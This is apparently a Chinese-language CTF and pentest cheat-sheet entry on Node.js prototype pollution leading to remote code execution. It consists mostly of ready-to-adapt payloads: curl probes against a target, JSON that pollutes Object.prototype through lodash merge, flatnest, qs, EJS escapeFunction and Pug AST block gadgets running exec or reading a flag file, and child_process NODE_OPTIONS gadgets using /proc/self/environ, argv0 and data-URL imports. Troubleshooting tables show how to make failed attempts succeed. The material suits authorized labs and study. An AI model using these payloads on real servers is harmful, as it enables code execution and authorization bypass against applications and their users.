---
id: nodejs-prototype-pollution-gadgets
title: "Node.js 原型链污染到 RCE：触发点与 EJS/Pug/child_process Gadget 查表"
category: 01-Web
subcategory: prototype-pollution
granularity: payload
summary: "Node.js 原型链污染触发点与 EJS/Pug/child_process RCE Gadget 查表。"
prerequisites:
  - "应用把攻击者可控 JSON/query 交给递归合并、clone、nest 或动态键赋值，且目标为普通对象。"
  - "污染后同一进程继续执行模板渲染或 child_process 派生；进程或 worker 重启会清掉污染。"
  - "Gadget 版本匹配：lodash < 4.17.5、旧 EJS/Pug 渲染路径或未加固的 Node child_process 路径。"
  - "只使用本地复现文件与授权靶场；RCE 命令用无害标记文件或回连 OAST 验证。"
reliability: medium
tags: [prototype-pollution, sspp, nodejs, javascript, lodash, flatnest, ejs, pug, child-process, node-options, gadget, rce, cve-2023-26135, cve-2019-7609]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Prototype Pollution/README.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-web/node-and-prototype.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/deserialization/nodejs-proto-prototype-pollution/README.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

先找“写入点”，再找“读取点”；只有后者在污染之后被触发，才会出现 RCE。以下任一信号均可作为入口线索：

| 写入/读取 Gadget | 触发判据与 payload 形态 | 版本或关键前提 |
|---|---|---|
| 递归 `merge`/`clone` | 输入 `{"__proto__":{"isAdmin":true}}` 或 `{"constructor":{"prototype":{...}}}`；合并到 `{}` 后新对象也带属性 | 经典 lodash `_.merge` < 4.17.5；自写 `merge`/`deep-extend` 等旧库 |
| `flatnest`（CVE-2023-26135） | `nest()` 的 `seek()` 解析 `[Circular (constructor.prototype)]`，后续点路径写进原型 | 1.0.1 只修 `insert()`；本地资料称 `seek()` 路径仍可污染 |
| `qs`/Express 键路径 | `__proto__[parameterLimit]=1`、`__proto__.allowDots=true`、`a[constructor][prototype]...` | 旧 `qs`/允许嵌套解析；现代版本常默认屏蔽 proto |
| Express 响应探测 | 污染 `json spaces` 后 JSON 缩进改变；污染 `status` 后响应变 510；污染 `exposedHeaders` 后出现 CORS 头 | 观察被动响应即可，适合黑盒确认污染源 |
| EJS 渲染 Gadget | 污染 `client=1` 与 `escapeFunction`，随后触发 `render()` | EJS 把 `escapeFunction` 插进生成函数体；具体补丁版本按 lockfile 核实 |
| Pug AST Gadget | 污染 `Object.prototype.block` 为 `Text` 节点，`line` 内为 JS；随后编译 Pug | 需存在污染源 + Pug 编译路径；本机样例配合 lodash < 4.17.5 |
| `child_process` env Gadget | 污染 `env` 与 `NODE_OPTIONS=--require /proc/self/environ`；触发 `fork`/`spawn` | Node 的 spawn 参数规范化用 `for...in` 枚举 env；Node 20 后部分 `CopyOptions` 加固 |
| `child_process` cmdline Gadget | 污染 `argv0` + `NODE_OPTIONS=--require /proc/self/cmdline`；触发 `exec`/`fork` | `argv0` 作为脚本片段落入 `/proc/self/cmdline`；需目标进程可读该文件 |
| Node `--import` data URL | `NODE_OPTIONS=--import data:text/javascript;base64,...` | 各版本 `NODE_OPTIONS` 允许的 loader/import 能力不同，按目标 Node 实测 |
| 特权字段读取 | 只写 `isAdmin=true` 或 `admin` 可直接改授权判断，不依赖命令执行 | 目标检查 `if (user.admin)` 且没有 own-property / schema 校验 |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- **污染三要素**：① attacker key 能走到 `target[key]`；② 能沿 `__proto__` 或 `constructor.prototype` 到达 `Object.prototype`；③ 污染后有一次属性读取或子进程派生。`JSON.parse` 本身把 `__proto__` 当普通 own key，只有递归合并或动态赋值才会写原型。
- **写入成功不等于 RCE**：很多限制只保留 own-property、`Object.create(null)`、`Map` 或 spread 拷贝；继承属性并不会被 `Object.keys`/JSON 序列化带出。Gadget 必须走普通属性访问（`opts.client`、`node.block`）或 `for...in` 枚举（child_process env）。
- **EJS Gadget 的闭合条件**：`client` 让 EJS 生成客户端函数路径，`escapeFunction` 被转成字符串插进生成代码；只污染其中一个，通常只得到错误或普通渲染。渲染参数若显式给了 own `client:false` / `escapeFunction`，会遮住原型值。
- **Pug Gadget 的闭合条件**：Pug 编译 AST 节点时会读取 `node.block`；该节点本来没有 own `block`，于是继承被污染的 Text 节点。`line` 要能成为编译后的 JS 语句，注入表达式要与目标 Pug 版本生成的模板函数形态兼容；存在 own `block` 或模板预编译缓存时，需要换触发模板/清缓存。
- **child_process env 的闭合条件**：触发函数可以是 `fork`、`spawn`、`exec`，但选项必须来自受污染的对象；`options.env` 为 `null` 时不会 fallback 到 `process.env`。`normalizeSpawnArguments` 用 `for...in` 枚举 env，因此原型上的键也会变成环境项；`NODE_OPTIONS` 要让子 Node 在启动时加载，载荷可用 `/proc/self/environ` 或 `/proc/self/cmdline` 承载。
- **加固差异**：Node 20+ 的若干 `CopyOptions()` 会拷贝用户 options，削弱 `stdio` 等对象的原型影响；`NODE_OPTIONS` + `--require /proc/self/environ` 这类环境/启动参数路径仍要按目标版本实测。`--import` 的 data-URL 支持在不同 Node 版本被收紧，没命中时改回 `--require`/argv0 路径。
- **进程边界**：污染只在当前 Node isolate 内生效。反向代理/PM2 重启、worker 隔离、请求结束销毁 VM、或渲染在另一进程中执行时，前一步污染到不了后一步；同一 worker 内、中间件到模板渲染链路才有价值。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

### 1) 黑盒探测写入点

```bash
# 假设 POST 端点会把 JSON 合并进配置对象；用三个低噪探针分开发
curl -si -X POST "$TARGET/api/settings" -H 'Content-Type: application/json' \
  --data '{"__proto__":{"json spaces":10,"status":510,"exposedHeaders":["x-proto-probe"]}}'

# 再发一个普通请求：缩进/状态码/CORS 头同时变化，基本可确认是服务端对象被污染
curl -si "$TARGET/api/echo" -H 'Origin: https://probe.example' | head -n 30
```

```bash
# Express 解析器/配置 Gadget 的常见键（按实际出现位置替换参数名）
?__proto__[parameterLimit]=1&a=1&b=2
?__proto__[ignoreQueryPrefix]=true&??foo=bar
?__proto__[allowDots]=true&foo.bar=baz
```

### 2) `flatnest` 循环引用写入

```json
{
  "x": "[Circular (constructor.prototype)]",
  "x.settings.enableJavaScriptEvaluation": true,
  "x.settings.suppressInsecureJavaScriptEnvironmentWarning": true
}
```

```text
前提：服务端对传入 JSON 调用 flatnest.nest()，随后有 happy-dom/VM 渲染用户 HTML 的路径。
若只拿到 Object.prototype 上的 settings 变化而无渲染入口，先停在污染确认，不把该 payload 当成独立 RCE。
```

### 3) EJS：`client` + `escapeFunction`

```json
{
  "__proto__": {
    "client": 1,
    "escapeFunction": "JSON.stringify; process.mainModule.require('child_process').exec('id > /tmp/pp-ejs-proof')"
  }
}
```

```bash
# 触发点：污染后任意走 Express res.render / ejs.render 的页面
curl -s "$TARGET/render/profile" >/dev/null
# 在授权靶场核对无回显命令是否落地；或改用 OAST 域名/HTTP 回连命令
ls -l /tmp/pp-ejs-proof 2>/dev/null
```

### 4) Pug：污染 AST 的 `block`

```json
{
  "constructor": {
    "prototype": {
      "block": {
        "type": "Text",
        "line": "1;pug_html+=global.process.mainModule.require('fs').readFileSync('/app/flag.txt').toString();//",
        "val": "x"
      }
    }
  },
  "word": "exploit"
}
```

```text
投递形态按入口调整：本地样例用 lodash < 4.17.5 的 _.merge 消化 JSON；
有的端点把 JSON 做 base64 后放在 ?data=...；提交后请求实际调用 Pug 编译的页面触发。
```

### 5) `child_process`：env/proc 与 import data URL

```javascript
// 本地复现 Gadget 的最小触发逻辑（a_file.js 可为任意已存在的小文件）
const { fork } = require("child_process");
const b = {};
b.__proto__.env = {
  EVIL: "console.log(require('child_process').execSync('id').toString())//"
};
b.__proto__.NODE_OPTIONS = "--require /proc/self/environ";
fork("./a_file.js");
```

```javascript
// 仅在新版 Node 的 NODE_OPTIONS 仍接受 data: import 时使用
const { fork } = require("child_process");
const js = "require('child_process').execSync('id > /tmp/pp-import-proof')";
const b = {};
b.__proto__.NODE_OPTIONS =
  "--import data:text/javascript;base64," + Buffer.from(js).toString("base64");
fork("./a_file.js");
```

```json
{
  "__proto__": {
    "NODE_OPTIONS": "--require /proc/self/cmdline",
    "argv0": "console.log(require('child_process').execSync('id').toString())//"
  }
}
```

```javascript
// Express/HTTP 端点若把 body 传给易受污染的 merge，可把上面的 JSON 原样作为 body
// 触发时机必须是“合并完成之后”的 fork/spawn/exec/render；请求解析前触发不会生效
app.post("/save", (req, res) => {
  mergeSafeLookingConfig(req.body);   // 换成本地复现中的易受污染实现
  res.json({ ok: true });
});
app.get("/render", (req, res) => res.render("index"));
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 探测 JSON 缩进/状态码都不变 | 只是 `JSON.parse` 没有合并 sink；或 `qs` 已屏蔽 proto；合并逻辑整体过滤危险键 | 找另一个递归 merge/clone 入口；改试 `constructor.prototype`；以服务端行为而非请求 200 判断是否污染 |
| 授权检查可绕过但 RCE 不落地 | 只证明读侧污染，目标不需要起进程/不渲染模板 | 枚举 Gadget 触发点：同一进程内的 `res.render`、`fork`、`spawn`、`exec`；先做 OAST/标记文件验证 |
| EJS payload 报语法错误或没执行 | `client` 与 `escapeFunction` 未同时继承；EJS 已补丁；模板选项有 own 属性遮掩 | 用不带命令的 `escapeFunction` 先确认能否改变输出；检查 EJS 版本/补丁与渲染选项；换 Pug/child_process 路线 |
| Pug 无反应或模板输出不变 | 没有对应 lodash < 4.17.5 sink；编译缓存命中；`line` 与当前 Pug 版本生成代码不兼容 | 清模板缓存/换未缓存模板；确认 pollution 后仍发生 Pug 编译；逐版本调整 `line` 的变量名与语句拼接 |
| child_process 未拉起子进程 | 路径没有 `fork`/`spawn`；Node 版本已用 `CopyOptions`；`NODE_OPTIONS` 被子 env 遮盖；`/proc` 路径不存在 | 检查实际选项对象与 Node 版本；改试 `--require /proc/self/cmdline` + `argv0`；确认子进程可读取 `/proc/self/environ` |
| 只在本机命令中出现文件，生产中无 | 工作进程重启导致污染丢失；命令路径/权限受限；stdout 未回传 | 在同一请求链里完成污染+触发；用 OAST DNS/HTTP 或可写标记文件；避免依赖输出回显 |
